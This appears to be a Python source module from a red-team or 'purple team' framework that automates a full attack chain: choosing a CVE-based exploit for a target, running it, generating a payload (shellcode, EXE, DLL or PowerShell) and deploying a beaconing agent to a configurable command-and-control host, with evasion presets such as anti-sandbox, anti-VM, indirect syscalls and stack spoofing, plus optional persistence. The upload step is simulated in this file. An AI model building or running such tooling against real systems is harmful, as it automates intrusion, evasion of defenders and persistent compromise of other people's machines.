#!/usr/bin/env python3
"""
Purple Suite Planner-Agent Integration
======================================
Wires agent creation and delivery into the attack planning pipeline.

Flow:
1. Attack Planner identifies vulnerable target
2. Exploit execution creates session
3. Session triggers agent deployment
4. Agent registers with C2
5. Post-exploitation automation begins
"""

import logging
import uuid
from dataclasses import dataclass, field
from datetime import datetime
from typing import Dict, List, Optional, Any, Callable

from .types import Host, Session, Platform
from .state import get_state_store, get_event_bus, EventType, Event
from .attack_planner import AttackPlanner, ExploitRecommendation
from .attack_executor import get_attack_engine, ExploitJob, ExecutionResult
from .agent_tasking import (
    get_tasking_manager, get_payload_generator,
    AgentConfig, CallbackConfig, CallbackType,
    EvasionTechnique, PersistenceMethod
)
from .post_exploitation import get_postex_engine

logger = logging.getLogger(__name__)


@dataclass
class DeploymentConfig:
    """Configuration for agent deployment."""
    # C2 Configuration
    c2_host: str = "127.0.0.1"
    c2_port: int = 443
    callback_type: CallbackType = CallbackType.HTTPS

    # Beacon Configuration
    beacon_interval: int = 60
    jitter_percent: int = 20

    # Payload Configuration
    payload_type: str = "staged"  # staged, stageless
    payload_format: str = "shellcode"  # shellcode, exe, dll, ps1

    # Evasion
    evasion_level: str = "medium"  # none, low, medium, high, paranoid
    evasion_techniques: List[EvasionTechnique] = field(default_factory=list)

    # Persistence
    auto_persist: bool = False
    persistence_methods: List[PersistenceMethod] = field(default_factory=list)

    # Platform
    target_platform: Platform = Platform.WINDOWS
    target_arch: str = "x64"


@dataclass
class DeploymentResult:
    """Result of agent deployment."""
    success: bool
    agent_id: Optional[str] = None
    session_id: Optional[str] = None
    deployment_method: str = ""
    error: Optional[str] = None
    payload_size: int = 0
    timestamp: datetime = field(default_factory=datetime.now)


class AgentDeployer:
    """
    Handles agent deployment after successful exploitation.
    """

    # Evasion presets
    EVASION_PRESETS = {
        "none": [],
        "low": [EvasionTechnique.ANTI_DEBUG],
        "medium": [
            EvasionTechnique.ANTI_DEBUG,
            EvasionTechnique.ANTI_SANDBOX,
            EvasionTechnique.SLEEP_OBFUSCATION,
        ],
        "high": [
            EvasionTechnique.ANTI_DEBUG,
            EvasionTechnique.ANTI_SANDBOX,
            EvasionTechnique.ANTI_VM,
            EvasionTechnique.SLEEP_OBFUSCATION,
            EvasionTechnique.DIRECT_SYSCALL,
            EvasionTechnique.HEAP_ENCRYPTION,
        ],
        "paranoid": [
            EvasionTechnique.ANTI_DEBUG,
            EvasionTechnique.ANTI_SANDBOX,
            EvasionTechnique.ANTI_VM,
            EvasionTechnique.SLEEP_OBFUSCATION,
            EvasionTechnique.INDIRECT_SYSCALL,
            EvasionTechnique.HEAP_ENCRYPTION,
            EvasionTechnique.STACK_SPOOFING,
            EvasionTechnique.JA3_RANDOMIZATION,
        ],
    }

    def __init__(self, config: DeploymentConfig):
        self.config = config
        self.state = get_state_store()
        self.event_bus = get_event_bus()
        self.tasking_manager = get_tasking_manager()
        self.payload_generator = get_payload_generator()

    def create_agent_config(self, target_host: str) -> AgentConfig:
        """Create agent configuration for deployment."""
        # Get evasion techniques
        evasion = self.config.evasion_techniques or self.EVASION_PRESETS.get(
            self.config.evasion_level, []
        )

        # Create callback configuration
        callback = CallbackConfig(
            callback_id=str(uuid.uuid4())[:8],
            callback_type=self.config.callback_type,
            host=self.config.c2_host,
            port=self.config.c2_port,
            beacon_interval=self.config.beacon_interval,
            jitter_percent=self.config.jitter_percent,
        )

        # Create agent configuration
        agent_config = AgentConfig(
            agent_id=str(uuid.uuid4())[:8],
            callbacks=[callback],
            platform=self.config.target_platform,
            arch=self.config.target_arch,
            beacon_interval=self.config.beacon_interval,
            jitter_percent=self.config.jitter_percent,
            evasion_techniques=evasion,
            persistence_methods=self.config.persistence_methods,
            auto_persist=self.config.auto_persist,
        )

        # Register with tasking manager
        self.tasking_manager.register_agent(agent_config)

        return agent_config

    def generate_payload(self, agent_config: AgentConfig) -> bytes:
        """Generate payload for agent deployment."""
        if self.config.payload_format == "shellcode":
            return self.payload_generator.generate_shellcode(agent_config)
        elif self.config.payload_format == "exe":
            return self.payload_generator.generate_exe(agent_config)
        elif self.config.payload_format == "dll":
            return self.payload_generator.generate_dll(agent_config)
        elif self.config.payload_format == "ps1":
            return self.payload_generator.generate_powershell(agent_config).encode()
        else:
            return self.payload_generator.generate_shellcode(agent_config)

    def deploy_via_session(self, session: Session) -> DeploymentResult:
        """
        Deploy agent via existing session.
        This is called after successful exploitation.
        """
        try:
            # Create agent config
            agent_config = self.create_agent_config(session.host)

            # Generate payload
            payload = self.generate_payload(agent_config)

            # Deploy payload via session
            # This would use the session to upload and execute the payload
            # For now, we simulate this step

            logger.info(f"Deploying agent {agent_config.agent_id} to {session.host}")
            logger.info(f"Payload format: {self.config.payload_format}, size: {len(payload)} bytes")

            # Emit deployment event
            self.event_bus.publish(Event(
                type=EventType.TASK_COMPLETED,
                source="deployer",
                data={
                    "action": "agent_deploy",
                    "agent_id": agent_config.agent_id,
                    "session_id": session.session_id,
                    "host": session.host,
                    "payload_size": len(payload)
                }
            ))

            return DeploymentResult(
                success=True,
                agent_id=agent_config.agent_id,
                session_id=session.session_id,
                deployment_method="session_upload",
                payload_size=len(payload)
            )

        except Exception as e:
            logger.error(f"Agent deployment failed: {e}")
            return DeploymentResult(
                success=False,
                error=str(e)
            )


class PlannerAgentBridge:
    """
    Bridges the attack planner to agent deployment.
    Automates the full attack chain:
    Scan → Exploit → Session → Agent → Post-Ex
    """

    def __init__(self, deployment_config: Optional[DeploymentConfig] = None):
        self.config = deployment_config or DeploymentConfig()
        self.state = get_state_store()
        self.event_bus = get_event_bus()
        self.planner = AttackPlanner()
        self.attack_engine = get_attack_engine()
        self.deployer = AgentDeployer(self.config)
        self.postex_engine = get_postex_engine()

        # Callbacks
        self._on_agent_deployed: List[Callable[[DeploymentResult], None]] = []

        # Wire up event handlers
        self._setup_event_handlers()

    def _setup_event_handlers(self):
        """Set up event handlers for automation."""
        # When session is opened, deploy agent
        self.event_bus.subscribe(
            EventType.SESSION_OPENED,
            self._on_session_opened
        )

        # When agent registers, start post-ex
        self.event_bus.subscribe(
            EventType.AGENT_REGISTERED,
            self._on_agent_registered
        )

    def _on_session_opened(self, event: Event):
        """Handle new session - deploy agent."""
        session_id = event.data.get("session_id")
        if not session_id:
            return

        session = self.state.get_session(session_id)
        if not session:
            return

        # Deploy agent
        logger.info(f"Session opened on {session.host} - deploying agent")
        result = self.deployer.deploy_via_session(session)

        if result.success:
            logger.info(f"Agent {result.agent_id} deployed to {session.host}")
        else:
            logger.error(f"Agent deployment failed: {result.error}")

        # Notify callbacks
        for callback in self._on_agent_deployed:
            try:
                callback(result)
            except Exception:
                pass

    def _on_agent_registered(self, event: Event):
        """Handle agent registration - start post-ex."""
        agent_id = event.data.get("agent_id")
        if not agent_id:
            return

        logger.info(f"Agent {agent_id} registered - initiating post-exploitation")

        # Post-ex engine will handle this via its own event subscription

    def execute_full_attack(self, target_host: Host,
                           dry_run: bool = False) -> Dict[str, Any]:
        """
        Execute full attack chain on a target.

        Steps:
        1. Analyze target with planner
        2. Select best exploit
        3. Execute exploit
        4. Deploy agent on session
        5. Start post-exploitation

        Returns summary of results.
        """
        results = {
            "target": target_host.ip,
            "hostname": target_host.hostname,
            "phases": {},
            "success": False,
            "agent_id": None,
            "session_id": None,
        }

        # Phase 1: Analysis
        logger.info(f"Phase 1: Analyzing target {target_host.ip}")
        recommendations = self.planner.analyze_host(target_host)
        results["phases"]["analysis"] = {
            "recommendations": len(recommendations),
            "top_cves": [r.cve_id for r in recommendations[:5]]
        }

        if not recommendations:
            results["phases"]["analysis"]["error"] = "No exploitable vulnerabilities found"
            return results

        # Phase 2: Exploit Selection
        logger.info(f"Phase 2: Selecting exploit")
        best_rec = recommendations[0]
        results["phases"]["exploit_selection"] = {
            "cve": best_rec.cve_id,
            "exploit": best_rec.exploit_module,
            "confidence": best_rec.confidence,
            "risk": best_rec.risk_level.name
        }

        # Phase 3: Exploitation
        logger.info(f"Phase 3: Executing exploit {best_rec.exploit_module}")
        job = self.attack_engine.create_job_from_recommendation(
            best_rec,
            target_host.ip,
            best_rec.service_port or 445
        )

        if not job:
            results["phases"]["exploitation"] = {"error": "Could not create exploit job"}
            return results

        if dry_run:
            results["phases"]["exploitation"] = {
                "dry_run": True,
                "job_id": job.job_id,
                "exploit": job.exploit_path
            }
            return results

        # Execute
        exec_result = self.attack_engine.execute_now(job)
        results["phases"]["exploitation"] = {
            "success": exec_result.success,
            "session_id": exec_result.session_id,
            "duration": exec_result.duration_seconds
        }

        if not exec_result.success:
            results["phases"]["exploitation"]["error"] = exec_result.error
            return results

        results["session_id"] = exec_result.session_id
        results["success"] = True

        # Phase 4 & 5: Agent deployment and post-ex happen automatically
        # via event handlers

        results["phases"]["agent_deployment"] = {
            "status": "triggered_automatically",
            "note": "Agent deployment triggered by SESSION_OPENED event"
        }

        results["phases"]["post_exploitation"] = {
            "status": "triggered_automatically",
            "note": "Post-ex triggered by AGENT_REGISTERED event"
        }

        return results

    def on_agent_deployed(self, callback: Callable[[DeploymentResult], None]):
        """Register callback for agent deployment."""
        self._on_agent_deployed.append(callback)

    def configure_deployment(self,
                            c2_host: str = None,
                            c2_port: int = None,
                            evasion_level: str = None,
                            auto_persist: bool = None):
        """Update deployment configuration."""
        if c2_host:
            self.config.c2_host = c2_host
        if c2_port:
            self.config.c2_port = c2_port
        if evasion_level:
            self.config.evasion_level = evasion_level
        if auto_persist is not None:
            self.config.auto_persist = auto_persist

        # Recreate deployer with new config
        self.deployer = AgentDeployer(self.config)


# Convenience functions
_bridge: Optional[PlannerAgentBridge] = None


def get_planner_agent_bridge(config: Optional[DeploymentConfig] = None) -> PlannerAgentBridge:
    """Get the global planner-agent bridge."""
    global _bridge
    if _bridge is None:
        _bridge = PlannerAgentBridge(config)
    return _bridge


def reset_bridge():
    """Reset the bridge."""
    global _bridge
    _bridge = None


def auto_attack(target: Host, c2_host: str, c2_port: int = 443,
                dry_run: bool = False) -> Dict[str, Any]:
    """
    Convenience function for automated attack.

    Usage:
        from core.planner_agent_integration import auto_attack

        result = auto_attack(
            target=host,
            c2_host="192.168.1.100",
            c2_port=443,
            dry_run=True
        )
    """
    config = DeploymentConfig(
        c2_host=c2_host,
        c2_port=c2_port
    )
    bridge = get_planner_agent_bridge(config)
    return bridge.execute_full_attack(target, dry_run=dry_run)
